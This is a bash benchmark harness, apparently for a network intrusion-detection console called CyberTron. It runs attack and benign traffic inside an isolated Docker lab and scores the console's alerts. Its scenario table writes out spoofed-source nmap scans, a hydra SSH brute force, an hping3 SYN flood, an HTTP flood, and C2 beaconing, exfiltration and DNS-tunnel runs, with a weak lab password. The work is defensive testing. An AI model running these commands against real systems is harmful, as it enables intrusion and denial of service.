#!/usr/bin/env bash
# CyberTron scenario harness: run real attacks + benign traffic in an isolated Docker lab,
# log every attack window, then score the console's verdicts/alerts against that log.
#
#   benchmark/run_scenarios.sh [--console URL] [--scenarios all|a,b,c] [--repeat N]
#                              [--out DIR] [--keep-lab] [--email E --password P]
#                              [--gap S] [--flush-wait S] [--source auto|api|db] [--no-build]
#
# SAFETY: all attacks run inside the `cybertron-lab` Docker network (internal, no gateway) and
# only ever target the lab containers (10.77.0.0/16). Never change the targets to real hosts.
# See benchmark/README.md.
set -euo pipefail

BENCH_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$BENCH_DIR/.." && pwd)"
LAB_DIR="$BENCH_DIR/lab"

ALL_SCENARIOS=(benign_web benign_ssh port_scan service_scan ssh_bruteforce syn_flood
  http_flood beaconing exfiltration dns_tunnel)

CONSOLE="http://localhost:8080"
AGENT_CONSOLE=""           # console URL as seen from the victim container (derived if empty)
SCENARIOS="all"
REPEAT=1
OUT=""
KEEP_LAB=0
EMAIL=""
PASSWORD=""
GAP=35                     # quiet seconds between scenarios (nfstream idle timeout is 15 s)
FLUSH_WAIT=60              # seconds after the last scenario before scoring
SOURCE="auto"              # where score.py reads flows from
BUILD=1

# Lab addresses (fixed in lab/docker-compose.yml): victim .0.10, client .0.20, attacker .0.66, c2 .0.99.
# Each scenario additionally gets its own source alias 10.77.<repeat>.<100+index>.
VICTIM_IP=10.77.0.10
C2_IP=10.77.0.99
LAB_PASSWORD=sunshine      # lab-only weak password of `labuser` on the victim (see victim.Dockerfile)

usage() { sed -n '2,12p' "${BASH_SOURCE[0]}" | sed 's/^# \{0,1\}//'; }
log() { printf '\033[1;36m[bench %s]\033[0m %s\n' "$(date +%H:%M:%S)" "$*" >&2; }
die() { printf '\033[1;31m[bench] ERROR:\033[0m %s\n' "$*" >&2; exit 1; }

while [[ $# -gt 0 ]]; do
  case "$1" in
    --console) CONSOLE="${2%/}"; shift 2 ;;
    --agent-console) AGENT_CONSOLE="${2%/}"; shift 2 ;;
    --scenarios) SCENARIOS="$2"; shift 2 ;;
    --repeat) REPEAT="$2"; shift 2 ;;
    --out) OUT="$2"; shift 2 ;;
    --keep-lab) KEEP_LAB=1; shift ;;
    --email) EMAIL="$2"; shift 2 ;;
    --password) PASSWORD="$2"; shift 2 ;;
    --gap) GAP="$2"; shift 2 ;;
    --flush-wait) FLUSH_WAIT="$2"; shift 2 ;;
    --source) SOURCE="$2"; shift 2 ;;
    --no-build) BUILD=0; shift ;;
    -h | --help) usage; exit 0 ;;
    *) usage; die "unknown argument: $1" ;;
  esac
done

[[ "$REPEAT" =~ ^[1-9][0-9]?$ ]] || die "--repeat must be 1..99"
[[ "$GAP" =~ ^[0-9]+$ && "$FLUSH_WAIT" =~ ^[0-9]+$ ]] || die "--gap/--flush-wait must be integers"
case "$SOURCE" in auto | api | db) ;; *) die "--source must be auto, api or db" ;; esac

if [[ "$SCENARIOS" == "all" ]]; then
  SELECTED=("${ALL_SCENARIOS[@]}")
else
  IFS=',' read -r -a SELECTED <<<"$SCENARIOS"
  for s in "${SELECTED[@]}"; do
    [[ " ${ALL_SCENARIOS[*]} " == *" $s "* ]] || die "unknown scenario '$s' (known: ${ALL_SCENARIOS[*]})"
  done
fi

if [[ -z "$AGENT_CONSOLE" ]]; then
  AGENT_CONSOLE="$(printf '%s' "$CONSOLE" | sed -E 's#://(localhost|127\.0\.0\.1)([:/]|$)#://host.docker.internal\2#')"
fi
API="$CONSOLE/api/v1"
TS="$(date -u +%Y%m%dT%H%M%SZ)"
OUT="${OUT:-$BENCH_DIR/results/$TS}"
mkdir -p "$OUT"
OUT="$(cd "$OUT" && pwd)"
ATTACK_LOG="$OUT/attack_log.csv"
export LAB_STATE_DIR="$LAB_DIR/.state"
LAB=(docker compose -f "$LAB_DIR/docker-compose.yml" -p cybertron-lab)
WORK="$(mktemp -d "${TMPDIR:-/tmp}/cybertron-bench.XXXXXX")"

cleanup() {
  local rc=$?
  if [[ $KEEP_LAB -eq 0 ]]; then
    log "tearing down the lab (use --keep-lab to keep it)"
    "${LAB[@]}" down -v --remove-orphans >/dev/null 2>&1 || true
  else
    log "lab kept running: docker compose -p cybertron-lab ps"
  fi
  rm -rf -- "$WORK"
  exit "$rc"
}
trap cleanup EXIT
trap 'exit 130' INT TERM

now_utc() { python3 -c 'import datetime as d; print(d.datetime.now(d.timezone.utc).isoformat(timespec="milliseconds").replace("+00:00","Z"))'; }
json_get() { python3 -c 'import json,sys; d=json.load(sys.stdin); print(eval(sys.argv[1]))' "$1"; }

# api <METHOD> <path> [json-body] -> body on stdout; fails on non-2xx
api() {
  local method="$1" path="$2" body="${3:-}" code
  local args=(-sS -o "$WORK/resp" -w '%{http_code}' -X "$method" "$API$path" -H 'Accept: application/json')
  [[ -n "$body" ]] && args+=(-H 'Content-Type: application/json' --data "$body")
  [[ -n "${JWT:-}" ]] && args+=(-H "Authorization: Bearer $JWT")
  local attempt
  for attempt in 1 2 3 4 5 6 7 8; do  # ride out console restarts (connection refused / 502 / 503)
    code="$(curl "${args[@]}")" || code=000
    [[ "$code" == 000 || "$code" == 5* || "$code" == 429 ]] || break
    if (( attempt < 8 )); then
      if [[ "$code" == 429 ]]; then log "  console rate limit on $path; waiting 15s"; sleep 15
      else sleep $(( attempt * 2 )); fi
    fi
  done
  [[ "$code" != 000 ]] || die "curl $method $path failed (is the console up at $CONSOLE?)"
  [[ "$code" == 2* ]] || die "$method $path -> HTTP $code: $(head -c 300 "$WORK/resp")"
  cat "$WORK/resp"
}

# lab_exec <service> <shell-command>  (runs as root inside the lab container)
lab_exec() { "${LAB[@]}" exec -T "$1" bash -c "$2"; }

# Give a container a per-scenario source IP on its lab NIC and route traffic to <dst> from it.
# Unique source IPs make attribution exact and stop the console's alert de-duplication
# (one alert per src/dst/tier/family per 5 min) from hiding a later scenario's detection.
# shellcheck disable=SC2016  # expanded inside the container, not here
SRC_SETUP='lif=$(ip -o -4 addr show | awk '"'"'$4 ~ /^10\.77\./ {print $2; exit}'"'"'); lif=${lif%%@*}'
set_source() { # <service> <alias> <dst>
  lab_exec "$1" "$SRC_SETUP; ip addr add $2/16 dev \$lif 2>/dev/null || true; ip route replace $3/32 dev \$lif src $2"
}
clear_source() { # <service> <alias> <dst>
  lab_exec "$1" "$SRC_SETUP; ip route del $3/32 2>/dev/null || true; ip addr del $2/16 dev \$lif 2>/dev/null || true" || true
}

# scenario_spec <name> <src_alias> -> sets S_LABEL S_SERVICE S_ATTACKER S_TARGET S_ROUTE_DST S_CMD
scenario_spec() {
  local name="$1" src="$2"
  S_SERVICE=attacker; S_LABEL=attack; S_ATTACKER="$src"; S_TARGET="$VICTIM_IP"; S_ROUTE_DST="$VICTIM_IP"
  case "$name" in
    benign_web) S_SERVICE=client; S_LABEL=benign
      S_CMD="/lab/benign_web.sh $VICTIM_IP 40" ;;
    benign_ssh) S_SERVICE=client; S_LABEL=benign
      S_CMD="/lab/benign_ssh.sh $VICTIM_IP 5 $LAB_PASSWORD" ;;
    port_scan)
      S_CMD="nmap -sS -Pn -n -T4 --max-rate 400 --top-ports 1000 -e eth0 -S $src $VICTIM_IP" ;;
    service_scan)
      S_CMD="nmap -sV -Pn -n -T4 -p 21,22,25,80,443,3306,8080 -e eth0 -S $src $VICTIM_IP" ;;
    ssh_bruteforce)
      S_CMD="timeout 60 hydra -I -q -L /lab/users.txt -P /lab/passwords.txt -t 4 -f ssh://$VICTIM_IP || true" ;;
    syn_flood)
      S_CMD="timeout 40 hping3 -q -I eth0 -S -p 80 -i u2000 -c 10000 -a $src $VICTIM_IP || true" ;;
    http_flood)
      S_CMD="ab -q -n 4000 -c 20 -s 10 http://$VICTIM_IP/ | grep -E 'Complete requests|Requests per second' || true" ;;
    beaconing) S_SERVICE=victim; S_ATTACKER="$C2_IP"; S_TARGET="$src"; S_ROUTE_DST="$C2_IP"
      S_CMD="python3 /lab/beacon.py $C2_IP 60 5" ;;
    exfiltration) S_SERVICE=victim; S_ATTACKER="$C2_IP"; S_TARGET="$src"; S_ROUTE_DST="$C2_IP"
      S_CMD="python3 /lab/exfil.py $C2_IP 20 1 0.5" ;;
    dns_tunnel) S_SERVICE=victim; S_ATTACKER="$C2_IP"; S_TARGET="$src"; S_ROUTE_DST="$C2_IP"
      S_CMD="python3 /lab/dns_tunnel.py $C2_IP 40 8" ;;
    *) die "no spec for scenario $name" ;;
  esac
}

csv_quote() { local s="${1//\"/\"\"}"; printf '"%s"' "$s"; }

# ------------------------------------------------------------------------------ preflight
command -v docker >/dev/null || die "docker is required"
command -v python3 >/dev/null || die "python3 is required"
docker info >/dev/null 2>&1 || die "docker daemon is not running"
log "console: $CONSOLE (victim agent uses $AGENT_CONSOLE)"
api GET /health >/dev/null
log "scenarios: ${SELECTED[*]} x$REPEAT  ->  $OUT"

# ------------------------------------------------------------------------- console user
CRED_FILE="$LAB_DIR/.bench-credentials"
if [[ -z "$EMAIL" && -f "$CRED_FILE" ]]; then
  # Reuse the benchmark user of a previous run on the same console (registration is rate
  # limited to 5/hour/IP). Each run enrols a fresh agent and is scored by agent_id only.
  prev_console="$(sed -n 's/^BENCH_CONSOLE=//p' "$CRED_FILE")"
  if [[ "$prev_console" == "$CONSOLE" ]]; then
    EMAIL="$(sed -n 's/^BENCH_EMAIL=//p' "$CRED_FILE")"
    PASSWORD="$(sed -n 's/^BENCH_PASSWORD=//p' "$CRED_FILE")"
    log "reusing benchmark console user $EMAIL (delete $CRED_FILE to create a new one)"
  fi
fi
if [[ -z "$EMAIL" ]]; then
  EMAIL="bench-$TS-$(python3 -c 'import secrets; print(secrets.token_hex(3))')@example.com"
  PASSWORD="bench-$(python3 -c 'import secrets; print(secrets.token_urlsafe(12))')"
  JWT=""
  api POST /auth/register "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" >/dev/null
  log "created throwaway console user $EMAIL"
fi
[[ -n "$PASSWORD" ]] || die "--email needs --password"
JWT=""
JWT="$(api POST /auth/login "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" | json_get 'd["access_token"]')"
# Saved (gitignored, 0600): reused by the next run and needed to re-score (README "Re-scoring").
( umask 077; mkdir -p "$LAB_STATE_DIR"; printf 'BENCH_EMAIL=%s\nBENCH_PASSWORD=%s\nBENCH_CONSOLE=%s\n' \
    "$EMAIL" "$PASSWORD" "$CONSOLE" >"$CRED_FILE" )
ENROLL_TOKEN="$(api POST /agents/enrollment-tokens '{}' | json_get 'd["token"]')"

# ---------------------------------------------------------------------------- lab up
rm -rf "$LAB_STATE_DIR"
mkdir -p "$LAB_STATE_DIR/etc"
"${LAB[@]}" down -v --remove-orphans >/dev/null 2>&1 || true
if [[ $BUILD -eq 1 ]]; then
  log "building lab images (first run takes a few minutes)"
  "${LAB[@]}" build -q
fi
log "starting lab containers"
"${LAB[@]}" up -d --no-build >/dev/null

log "enrolling the victim agent"
lab_exec victim "cybertron-agent enroll --console '$AGENT_CONSOLE' --token '$ENROLL_TOKEN' \
  --name 'lab-victim-$TS' --config /etc/cybertron/enroll.json >/dev/null && python3 - <<'PY'
import json, os
p = '/etc/cybertron/enroll.json'
cfg = json.load(open(p))
cfg['flush_interval_s'] = 2
json.dump(cfg, open(p, 'w'), indent=2)
os.replace(p, '/etc/cybertron/agent.json')
PY"
AGENT_ID="$(json_get 'd["agent_id"]' <"$LAB_STATE_DIR/etc/agent.json")"
printf 'BENCH_AGENT_ID=%s\n' "$AGENT_ID" >>"$CRED_FILE"
log "agent $AGENT_ID enrolled"

log "warming up: waiting for the agent to come online and ship its first flows"
online=0
for _ in $(seq 1 60); do
  lab_exec client "curl -s -o /dev/null --max-time 3 http://$VICTIM_IP/ || true"
  online="$(api GET /agents | json_get "sum(1 for a in d if a['id']=='$AGENT_ID' and a['online'])")"
  flows="$(api GET "/flows?limit=1&agent_id=$AGENT_ID" | json_get 'len(d)')"
  [[ "$online" == "1" && "$flows" -ge 1 ]] && break
  sleep 5
done
[[ "$online" == "1" && "${flows:-0}" -ge 1 ]] || {
  "${LAB[@]}" logs --tail 40 victim >&2 || true
  die "agent did not come online / ship flows within 5 min"
}
log "agent online and shipping; quiet period ${GAP}s before the first scenario"
sleep "$GAP"

# --------------------------------------------------------------------------- scenarios
echo "scenario,label,start_utc,end_utc,attacker_ip,target_ip,command" >"$ATTACK_LOG"
total=$(( ${#SELECTED[@]} * REPEAT )); n=0
for r in $(seq 1 "$REPEAT"); do
  for name in "${SELECTED[@]}"; do
    n=$(( n + 1 ))
    idx=0
    for i in "${!ALL_SCENARIOS[@]}"; do [[ "${ALL_SCENARIOS[$i]}" == "$name" ]] && idx=$i; done
    alias_ip="10.77.$r.$(( 100 + idx ))"
    scenario_spec "$name" "$alias_ip"
    log "[$n/$total] $name ($S_LABEL) from $alias_ip via $S_SERVICE"
    set_source "$S_SERVICE" "$alias_ip" "$S_ROUTE_DST"
    start="$(now_utc)"
    if ! lab_exec "$S_SERVICE" "timeout 120 bash -c $(printf '%q' "$S_CMD")" >"$WORK/scn.out" 2>&1; then
      log "  (command exited non-zero; continuing)"
    fi
    end="$(now_utc)"
    sed 's/^/    | /' "$WORK/scn.out" | tail -n 4 >&2
    clear_source "$S_SERVICE" "$alias_ip" "$S_ROUTE_DST"
    printf '%s,%s,%s,%s,%s,%s,%s\n' "$name" "$S_LABEL" "$start" "$end" "$S_ATTACKER" "$S_TARGET" \
      "$(csv_quote "$S_SERVICE: $S_CMD")" >>"$ATTACK_LOG"
    if (( n < total )); then
      log "  quiet ${GAP}s"
      sleep "$GAP"
    fi
  done
done

log "all scenarios done; waiting ${FLUSH_WAIT}s for flow export + scoring to flush"
sleep "$FLUSH_WAIT"

# ------------------------------------------------------------------------------ score
if [[ "$SOURCE" == "auto" ]]; then
  SOURCE=api
  if [[ "$CONSOLE" =~ ://(localhost|127\.0\.0\.1)([:/]|$) ]] &&
    [[ -n "$(docker compose -f "$REPO_ROOT/deploy/docker-compose.yml" ps -q postgres 2>/dev/null)" ]]; then
    SOURCE=db
  fi
fi
log "scoring (flow source: $SOURCE)"
export BENCH_PASSWORD="$PASSWORD"   # passed via env, not argv
SCORE_ARGS=(--console "$CONSOLE" --email "$EMAIL" --agent-id "$AGENT_ID"
  --attack-log "$ATTACK_LOG" --out "$OUT")
[[ "$SOURCE" == "db" ]] && SCORE_ARGS+=(--from-db)
if python3 -c 'import matplotlib' 2>/dev/null; then
  python3 "$BENCH_DIR/score.py" "${SCORE_ARGS[@]}"
elif command -v uv >/dev/null 2>&1; then
  uv run -q --no-project --python 3.12 --with matplotlib==3.11.2 python "$BENCH_DIR/score.py" "${SCORE_ARGS[@]}" ||
    python3 "$BENCH_DIR/score.py" "${SCORE_ARGS[@]}"
else
  python3 "$BENCH_DIR/score.py" "${SCORE_ARGS[@]}"
fi
"${LAB[@]}" logs --no-color victim >"$WORK/victim.log" 2>&1 || true
tail -n 200 "$WORK/victim.log" >"$OUT/victim_agent.log" || true
log "done: $OUT/RESULTS.md"
